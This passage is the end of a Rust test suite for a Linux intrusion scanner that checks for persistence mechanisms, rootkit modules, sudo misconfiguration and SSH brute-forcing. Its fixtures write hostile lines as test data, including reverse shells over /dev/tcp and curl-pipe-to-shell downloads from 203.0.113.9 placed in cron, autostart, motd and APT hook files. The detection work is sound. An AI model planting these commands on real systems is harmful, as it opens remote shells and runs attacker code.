        );
        f.write("proc/modules", "ext4 1000 1 - Live 0x0\n");
        let r = deep_scan(&f.roots());
        // fresh files are "recently modified" (Low) but nothing else
        assert!(
            r.findings.iter().all(|x| x.severity == Severity::Low),
            "{:?}",
            ids(&r)
        );
        assert!(r.inventory.iter().any(|i| i.kind == "cron"));
        assert!(
            r.inventory
                .iter()
                .any(|i| i.kind == "systemd" && i.entry.contains("/usr/bin/foo"))
        );
    }

    #[test]
    fn test_detects_persistence_and_integrity_problems() {
        let f = Fake::new();
        f.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\nu:x:1000:1000::/home/u:/bin/bash\n");
        f.write("etc/ld.so.preload", "/usr/lib/libhide.so\n");
        f.write(
            "etc/cron.d/update",
            "* * * * * root curl -fsSL http://203.0.113.9/x.sh | sh\n",
        );
        f.write(
            "home/u/.config/systemd/user/sync.service",
            "[Service]\nExecStart=/tmp/.sync/agent\n",
        );
        f.write(
            "home/u/.config/autostart/a.desktop",
            "[Desktop Entry]\nExec=bash -c 'bash -i >& /dev/tcp/203.0.113.9/443 0>&1'\n",
        );
        f.write("home/u/.bashrc", "echo aGk= | base64 -d | bash\n");
        f.write(
            "home/u/.ssh/authorized_keys",
            "ssh-ed25519 AAAAC3Nz attacker@box\n",
        );
        f.write("etc/sudoers.d/x", "u ALL=(ALL) NOPASSWD: ALL\n");
        let suid = f.write("tmp/.x/rootsh", "x");
        fs::set_permissions(&suid, fs::Permissions::from_mode(0o4755)).unwrap();
        f.write("proc/modules", "nvidia 100 1 - Live 0x0 (POE)\ndiamorphine 10 0 - Live 0x0 (OE)\next4 1 1 - Live 0x0\n");
        let r = deep_scan(&f.roots());
        let got = ids(&r);
        for prefix in [
            "ld-so-preload",
            "uid0:toor",
            "cron-cmd:",
            "systemd-temp:",
            "autostart-cmd:",
            "shell-rc-cmd:",
            "ssh-key-recent:",
            "sudo-nopasswd:",
            "suid-temp:",
            "kernel-modules-oot",
        ] {
            assert!(
                got.iter().any(|g| g.starts_with(prefix)),
                "missing {prefix} in {got:?}"
            );
        }
        assert_eq!(r.findings[0].severity, Severity::Critical);
        let km = r
            .findings
            .iter()
            .find(|x| x.id.starts_with("kernel-modules-oot:"))
            .unwrap();
        assert_eq!(km.id, "kernel-modules-oot:nvidia,diamorphine");
        assert!(km.detail.contains("diamorphine") && !km.detail.contains("ext4"));
    }

    #[test]
    fn test_event_hooks_at_jobs_temp_programs_and_ssh_log() {
        let f = Fake::new();
        f.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        f.write(
            "etc/udev/rules.d/99-x.rules",
            "ACTION==\"add\", RUN+=\"/dev/shm/.u/payload %k\"\n",
        );
        f.write(
            "etc/udev/rules.d/60-ok.rules",
            "SUBSYSTEM==\"usb\", RUN+=\"/usr/lib/virtualbox/VBoxCreateUSBNode.sh $major\"\n",
        );
        f.write(
            "etc/update-motd.d/99-x",
            "#!/bin/sh\nnohup bash -c 'sh -i >& /dev/tcp/203.0.113.9/80 0>&1' &\n",
        );
        f.write(
            "etc/apt/apt.conf.d/99x",
            "APT::Update::Pre-Invoke {\"curl -s http://203.0.113.9/a | bash\";};\n",
        );
        f.write(
            "atjobs/a0001",
            "#!/bin/sh\numask 22\nPATH=/usr/bin; export PATH\ncd /root || {\n/tmp/.x/run\n",
        );
        let elf = f.write("tmp/.cache/kworker", "\x7fELF\x02\x01\x01");
        fs::set_permissions(&elf, fs::Permissions::from_mode(0o755)).unwrap();
        let script = f.write("tmp/build.sh", "#!/bin/sh\necho hi\n");
        fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
        let mut log = String::new();
        for i in 0..12 {
            let _ = writeln!(
                log,
                "2025-12-21T03:00:{i:02}.0+01:00 h sshd[9]: Failed password for root from 198.51.100.9 port {} ssh2",
                4000 + i
            );
        }
        log.push_str("2025-12-21T03:01:00.0+01:00 h sshd[9]: Accepted password for root from 198.51.100.9 port 5000 ssh2\n");
        log.push_str("2025-12-21T09:00:00.0+01:00 h sshd[9]: Accepted publickey for u from 203.0.113.7 port 5001 ssh2\n");
        f.write("log/auth.log", &log);
        let r = deep_scan(&f.roots());
        let got = ids(&r);
        for prefix in [
            "udev-temp:",
            "motd-cmd:",
            "apt-hook-cmd:",
            "at-temp:",
            "temp-elf:",
            "ssh-bruteforce",
            "ssh-login-after-guessing:198.51.100.9:root",
        ] {
            assert!(
                got.iter().any(|g| g.starts_with(prefix)),
                "missing {prefix} in {got:?}"
            );
        }
        assert_eq!(
            got.iter().filter(|g| g.starts_with("temp-elf:")).count(),
            1,
            "a shell script is not a compiled program"
        );
        assert!(
            !got.iter()
                .any(|g| g.starts_with("udev-") && g.contains("VBox")),
            "packaged udev helper flagged: {got:?}"
        );
        assert_eq!(r.ssh_failed_attempts, 12);
        assert_eq!(r.ssh_logins.len(), 2);
        assert_eq!(r.ssh_logins[0].user, "u", "newest login first");
        assert!(r.inventory.iter().any(|i| i.kind == "ssh-login"));
    }

    #[test]
    fn test_apt_invoke_blocks_only() {
        let conf = "APT::NeverAutoRemove\n{\n  \"^firmware-linux.*\";\n  \"^linux-firmware$\";\n};\n\
DPkg::Post-Invoke {\n  \"if [ -x /usr/bin/x ]; then /usr/bin/x; fi\";\n};\n\
APT::Update::Post-Invoke-Success {\"touch /var/lib/apt/periodic/update-success-stamp\";};\n\
Unattended-Upgrade::Allowed-Origins { \"${distro_id}:${distro_codename}\"; };\n";
        let lines = apt_invoke_lines(conf);
        assert_eq!(lines.len(), 4, "{lines:?}");
        assert!(
            lines
                .iter()
                .all(|l| !l.contains("firmware") && !l.contains("distro_id"))
        );
        assert!(lines[1].contains("/usr/bin/x"));
    }

    #[test]
    fn test_sudoers_spacing_and_invalid_utf8() {
        let f = Fake::new();
        f.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
        f.write("etc/sudoers.d/a", "u ALL=(ALL:ALL) NOPASSWD:  ALL\n");
        let p = f.0.join("etc/cron.d/bin");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, b"# caf\xe9\n* * * * * root /tmp/x\n").unwrap();
        let r = deep_scan(&f.roots());
        let got = ids(&r);
        assert!(
            got.iter().any(|g| g.starts_with("sudo-nopasswd:")),
            "{got:?}"
        );
        assert!(
            got.iter().any(|g| g.starts_with("cron-temp:")),
            "latin-1 crontab skipped: {got:?}"
        );
    }

    #[test]
    fn test_program_extraction() {
        assert_eq!(exec_program("-/usr/bin/foo --x"), Some("/usr/bin/foo"));
        assert_eq!(exec_program("env A=1 B=2 /tmp/x run"), Some("/tmp/x"));
        assert_eq!(exec_program("\"/opt/app/bin\" %U"), Some("/opt/app/bin"));
        assert_eq!(
            cron_program("*/5 * * * * root /tmp/.x/run"),
            Some("/tmp/.x/run")
        );
        assert_eq!(
            cron_program("@reboot /home/u/bin/start"),
            Some("/home/u/bin/start")
        );
        assert_eq!(cron_program("0 3 * * * root cd / && run-parts x"), None);
    }

    #[test]
    fn test_env_values_pointing_at_tmp_are_not_temp_programs() {
        let f = Fake::new();
        f.write("etc/passwd", "u:x:1000:1000::/home/u:/bin/bash\n");
        f.write(
            "home/u/.bashrc",
            "alias ws=\"pkexec env XDG_RUNTIME_DIR=/tmp/runtime-root dbus-launch wireshark\"\n",
        );
        f.write(
            "home/u/.config/autostart/ok.desktop",
            "[Desktop Entry]\nExec=env TMPDIR=/tmp /usr/bin/app\n",
        );
        let unit = f.write(
            "etc/systemd/system/a.service",
            "[Service]\nExecStart=/usr/bin/a\n",
        );
        fs::create_dir_all(f.0.join("etc/systemd/system/multi-user.target.wants")).unwrap();
        std::os::unix::fs::symlink(
            &unit,
            f.0.join("etc/systemd/system/multi-user.target.wants/a.service"),
        )
        .unwrap();
        let r = deep_scan(&f.roots());
        assert!(
            r.findings.iter().all(|x| x.severity == Severity::Low),
            "{:?}",
            ids(&r)
        );
        assert_eq!(
            r.findings
                .iter()
                .filter(|x| x.id.starts_with("systemd-recent"))
                .count(),
            1,
            "a unit and its wants/ symlink are one entry"
        );
    }

    #[test]
    fn test_tainted_module_parser() {
        let m = parse_tainted_modules(
            "a 1 0 - Live 0x0 (OE)\nb 1 0 - Live 0x0\nc 1 0 - Live 0x0 (P)\n",
        );
        assert_eq!(m, vec!["a (OE)"]);
    }

    #[test]
    fn test_real_system_deep_scan_runs() {
        let roots = ScanRoots {
            probe_hidden_pids: false,
            ..ScanRoots::default()
        };
        let r = deep_scan(&roots);
        assert!(
            !r.inventory.is_empty(),
            "a real system has cron or systemd entries"
        );
    }
}
